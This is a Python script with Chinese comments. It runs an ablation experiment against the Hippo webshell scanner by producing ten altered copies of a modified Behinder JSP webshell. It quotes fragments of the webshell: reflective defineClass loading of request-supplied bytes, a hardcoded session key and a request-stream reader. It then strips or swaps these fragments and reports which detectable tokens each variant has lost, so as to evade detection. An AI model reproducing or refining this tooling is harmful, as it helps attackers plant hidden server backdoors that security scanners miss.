# -*- coding: utf-8 -*-
# 河马 jsp_r18 消融实验：基于 s11 全反射版做单变量变形（每变体均全新一次性文件）
import os, sys

SRC = r"D:\冰蝎二开\downloads\fresh\sample11_jsp_fullreflect.jsp"
OUT = r"D:\冰蝎二开\downloads\ablation"

src = open(SRC, encoding="utf-8").read()

KEY_OLD = "String uzz0vc9y=new String(new char[]{'e','4','5','e','3','2','9','f','e','b','5','d','9','2','5','b'});"
SESSION_OLD = 'session.putValue("u",uzz0vc9y);'
READER_OLD = "request.getReader().readLine()"
EQUALS_OLD = "guqeeqxp.getClass().getMethod(lhklq3nmi(new int[]{101,113,117,97,108,115}),new Class[]{Object.class}).invoke(guqeeqxp,new Object[]{pageContext});"
NEWINST_OLD = "Object guqeeqxp=z1cy7u64k.newInstance();"
DEFCLS_OLD = ('java.lang.reflect.Method yyo9k47gb=ClassLoader.class.getDeclaredMethod(lhklq3nmi(new int[]{100,101,102,105,110,101,67,108,97,115,115}),'
              'new Class[]{byte[].class,int.class,int.class});yyo9k47gb.setAccessible(true);'
              'Class z1cy7u64k=(Class)yyo9k47gb.invoke(this.getClass().getClassLoader(),new Object[]{mesy9,Integer.valueOf(0),Integer.valueOf(mesy9.length)});')
KEY_NEW = "String uzz0vc9y=new String(new char[]{'7','a','c','3','f','1','9','d','0','b','8','e','2','5','4','c'});"
READER_NEW = "(new java.util.Scanner(request.getInputStream()).nextLine())"

def assert_old(frag, tag):
    if frag not in src:
        print("[FATAL] 源码不含锚点:", tag)
        sys.exit(1)

for frag, tag in [(KEY_OLD,'key'),(SESSION_OLD,'session'),(READER_OLD,'reader'),
                  (EQUALS_OLD,'equals'),(NEWINST_OLD,'newinst'),(DEFCLS_OLD,'defcls')]:
    assert_old(frag, tag)

variants = {
    # 单变量（各测一个骨架元素）
    "V1_no_session.jsp":  src.replace(SESSION_OLD, ""),                                   # 删 putValue
    "V2_setattr.jsp":     src.replace(SESSION_OLD, 'session.setAttribute("u",uzz0vc9y);'),# putValue→setAttribute
    "V3_no_reader.jsp":   src.replace(READER_OLD, READER_NEW),                            # 删 getReader/readLine token
    "V4_no_equals.jsp":   src.replace(EQUALS_OLD, "guqeeqxp.hashCode();"),                # 删 equals 调用+pageContext
    "V5_no_pagectx.jsp":  src.replace(EQUALS_OLD, EQUALS_OLD.replace("new Object[]{pageContext}", "new Object[]{null}")),  # 留 equals 反射，删 pageContext
    "V6_no_newinst.jsp":  src.replace(NEWINST_OLD, "Object guqeeqxp=null;"),              # 删 newInstance
    "V7_no_defcls.jsp":   src.replace(DEFCLS_OLD, "Class z1cy7u64k=this.getClass();"),    # 删 defineClass 反射链
    "V8_nokey.jsp":       src.replace(KEY_OLD, KEY_NEW),                                  # 随机密钥
    # 组合（逐级加面）
    "V9_ses_reader.jsp":  src.replace(SESSION_OLD, 'session.setAttribute("u",uzz0vc9y);').replace(READER_OLD, READER_NEW),
    "V10_surface.jsp":    src.replace(SESSION_OLD, 'session.setAttribute("u",uzz0vc9y);').replace(READER_OLD, READER_NEW).replace(KEY_OLD, KEY_NEW),
}

os.makedirs(OUT, exist_ok=True)
for name, code in variants.items():
    with open(os.path.join(OUT, name), "w", encoding="utf-8") as f:
        f.write(code)
    print("OK", name, len(code))

# 校验关键 token 消失
for name, code in variants.items():
    gone = []
    if SESSION_OLD.split('(')[0] not in code: gone.append("putValue")
    if "getReader" not in code and "readLine" not in code: gone.append("reader")
    if "pageContext" not in code: gone.append("pageContext")
    if "defineClass" not in code: gone.append("defcls(int数组编码,不可见)")
    if "'e','4','5'" not in code: gone.append("key")
    print(name, "已移除:", ",".join(gone) if gone else "无")
